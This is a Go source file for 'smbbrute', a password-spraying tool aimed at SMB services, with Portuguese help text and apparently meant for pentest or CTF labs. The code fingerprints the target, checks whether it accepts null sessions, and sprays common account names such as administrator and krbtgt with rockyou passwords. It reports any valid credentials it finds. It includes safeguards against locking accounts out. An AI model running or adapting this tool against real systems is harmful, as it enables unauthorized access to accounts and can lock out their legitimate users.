package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"syscall"
	"time"
)

const version = "1.0"
const toolName = "smbbrute"
const portaPadrao = 445

var usuariosComuns = []string{
	"administrator", "admin", "guest", "user", "usuario", "test", "teste",
	"backup", "service", "sql", "sqlservice", "helpdesk", "suporte", "support",
	"scanner", "printer", "smbuser", "ftp", "operator", "krbtgt",
}

type opcoes struct {
	comum
	dominio string
	semNull bool
}

func uso() {
	fmt.Fprintf(os.Stderr, `smbbrute %s — password spray de SMB (irmão do formbrute, para a porta 445)

USO
  smbbrute <host[:porta]> [opções]

CUIDADO, e é o desenho da ferramenta: em SMB a senha errada custa à conta do
alvo. Domínio bloqueia depois de N erros e conta bloqueada derruba o usuário
legítimo. Por isso aqui o padrão é SPRAY com wordlist CURTA (-max %d), e um
STATUS_ACCOUNT_LOCKED_OUT interrompe tudo na hora.

O que ele faz sozinho, sem flag nenhuma:
  • fingerprint anônimo: dialeto, host, domínio, SO, signing e null-auth
  • usa o DOMÍNIO anunciado pelo alvo (domínio errado = LOGON_FAILURE na senha certa)
  • usuários: %d comuns de SMB (administrator, guest, backup, sql…) — ou -l/-L
  • senhas: as %d primeiras da rockyou + %d sementes + derivadas do usuário
  • trata PASSWORD_EXPIRED / MUST_CHANGE / ACCOUNT_DISABLED como ACERTO (a senha está certa)
  • PARA em ACCOUNT_LOCKED_OUT, ACCESS_DENIED e NOT_SUPPORTED

ALVO
  <host[:porta]>    IP ou nome; porta %d por padrão
  -d <dominio>      domínio NTLM (padrão: o que o alvo anunciar)
  -sem-null         não testar sessão nula

CREDENCIAIS
  -l <usuario>      um usuário         | -L <arquivo>  lista de usuários
  -p <senha>        uma senha          | -P <arquivo>  wordlist (padrão: rockyou do SecLists)
  -max <n>          quantas senhas usar da wordlist (padrão %d; 0 = todas — leia o aviso acima)
  -por-usuario      esgota a wordlist de um usuário antes do próximo (NÃO recomendado em domínio)

REDE E SAÍDA
  -t <n>            conexões em paralelo (padrão 3)
  -rate <n/s>       teto de tentativas por segundo (0 = sem teto)
  -timeout <dur>    timeout por conexão (padrão 10s)
  -a                continua depois do primeiro acerto
  -o <arquivo>      grava as credenciais achadas (user:senha por linha)
  -v                mostra cada tentativa e o NT_STATUS literal
  -json             NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  smbbrute 172.20.2.67                          # fingerprint + spray curto
  smbbrute 172.20.2.67 -L usuarios.txt -p 'Verao@2025'   # spray de uma senha só
  smbbrute dc01.corp.lab -d CORP -L usuarios.txt -rate 0.5 -t 1   # domínio, devagar
  smbbrute 172.20.2.67 -json | tee ctf-01/logs/smbbrute.ndjson

Credencial JÁ conhecida se valida com o smbinfo (não gasta tentativa de conta).
Sai com 0 quando achou credencial, 1 quando não achou, 2 em erro de uso.
`, version, 60, len(usuariosComuns), 60, len(senhasSemente), portaPadrao, 60)
}

func parse(args []string) opcoes {
	var o opcoes
	fs := flag.NewFlagSet(toolName, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.Usage = uso
	fs.IntVar(&o.porta, "port", portaPadrao, "")
	fs.StringVar(&o.dominio, "d", "", "")
	fs.BoolVar(&o.semNull, "sem-null", false, "")
	fs.StringVar(&o.usuario, "l", "", "")
	fs.StringVar(&o.listaUsuarios, "L", "", "")
	fs.StringVar(&o.senha, "p", "", "")
	fs.BoolVar(&o.senhaVazia, "senha-vazia", false, "")
	fs.StringVar(&o.listaSenhas, "P", "", "")
	fs.IntVar(&o.max, "max", 60, "")
	fs.IntVar(&o.threads, "t", 3, "")
	fs.Float64Var(&o.rate, "rate", 0, "")
	fs.DurationVar(&o.timeout, "timeout", 10*time.Second, "")
	fs.BoolVar(&o.continuar, "a", false, "")
	fs.BoolVar(&o.spray, "spray", true, "")
	fs.BoolVar(&o.porUsuario, "por-usuario", false, "")
	fs.StringVar(&o.saida, "o", "", "")
	fs.BoolVar(&o.verbose, "v", false, "")
	fs.BoolVar(&o.jsonOut, "json", false, "")

	rest := parseComPosicional(fs, args)
	if len(rest) != 1 {
		uso()
		fmt.Fprintf(os.Stderr, "\n%s: informe exatamente um alvo\n", toolName)
		os.Exit(2)
	}
	o.alvo = rest[0]
	if h, p, err := net.SplitHostPort(o.alvo); err == nil {
		n, err := strconv.Atoi(p)
		if err != nil || n < 1 || n > 65535 {
			uso()
			fmt.Fprintf(os.Stderr, "\n%s: porta inválida em %q\n", toolName, o.alvo)
			os.Exit(2)
		}
		o.alvo, o.porta = h, n
	}
	o.validar()
	return o
}

func main() {
	o := parse(os.Args[1:])
	jsonOut = o.jsonOut
	emitBegin(os.Args[1:])

	sigCtx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()
	ctx, stop := context.WithCancel(sigCtx)
	defer stop()

	addr := net.JoinHostPort(o.alvo, strconv.Itoa(o.porta))
	proto := &smbProto{addr: addr, dominio: o.dominio, timeout: o.timeout}
	desc, err := proto.Preparar(ctx)
	if err != nil {
		fatal("%s não respondeu como SMB: %v", addr, err)
	}
	diga("[*] alvo: smb://%s — %s", addr, desc)
	emit("host", ev{
		"ip": o.alvo, "name": proto.Alvo, "domain": proto.Dominio,
		"os": proto.SO, "signing": proto.Signing, "source": toolName,
	})
	if proto.NullAuth && !o.semNull {
		diga("[+] SESSÃO NULA aceita (usuário e senha vazios)")
		emit("finding", ev{
			"ftype": "smb-null", "sev": "med",
			"title":  "SMB aceita sessão nula",
			"detail": "usuário e senha vazios autenticam em " + addr + " — enumere antes de gastar tentativa de conta",
			"host":   o.alvo, "port": o.porta,
			"cmds": []string{
				fmt.Sprintf("smbinfo %s", o.alvo),
				fmt.Sprintf("smbclient -N -L //%s", o.alvo),
			},
		})
	}
	if proto.Dominio != "" && o.dominio == "" {
		diga("[*] domínio: %q (anunciado pelo alvo; -d muda)", proto.Dominio)
	}

	m := &motor{
		o: &o.comum, p: proto, stop: stop, inicio: time.Now(),
		servico: "smb", ftype: "smb-credencial-fraca",
		repetir: func(t tentativa) string {
			d := ""
			if proto.dominio != "" {
				d = " -d " + proto.dominio
			}
			return fmt.Sprintf("smbinfo %s -u %s -p %s%s", o.alvo, t.usuario, t.senha, d)
		},
	}
	m.abrirSaida()
	if m.saida != nil {
		defer m.saida.Close()
	}
	if o.rate > 0 {
		tk := time.NewTicker(time.Duration(float64(time.Second) / o.rate))
		defer tk.Stop()
		m.tokens = tk.C
	}

	usuarios, origem := escolherUsuarios(&o.comum, usuariosComuns)
	senhas, fonte := carregarSenhas(&o.comum)
	if o.porUsuario {
		o.spray = false
		aviso("-por-usuario em SMB concentra os erros numa conta só: é o caminho mais curto para bloqueá-la")
	} else {
		o.spray = true
	}
	diga("[*] usuários (%s): %s", origem, resumoLista(usuarios))
	diga("[*] senhas: %d de %s + %d sementes + derivadas do usuário", len(senhas), fonte, len(senhasSemente))

	porConta := len(senhas) + len(senhasSemente) + 8
	diga("[*] modo spray, %d tentativa(s) por conta, %d conexões em paralelo", porConta, o.threads)
	if porConta > 5 {
		aviso("ATENÇÃO: %d tentativas por conta. Política de bloqueio típica é 3 a 10 — se este alvo tiver uma, contas vão travar. Para spray seguro: -p 'UmaSenhaSó' ou -max 3", porConta)
		emit("log", ev{"lvl": "warn", "msg": fmt.Sprintf("%d tentativas por conta pode estourar política de bloqueio", porConta)})
	}

	total := len(usuarios) * porConta
	m.estimarRitmo(ctx, total, len(usuarios)*(len(senhasSemente)+8))
	m.rodar(ctx, usuarios, senhas, total)

	if len(m.achados) > 0 {
		diga("[*] valide o alcance de cada credencial com: smbinfo %s -u <user> -p <senha>", o.alvo)
	}
	os.Exit(m.encerrar())
}
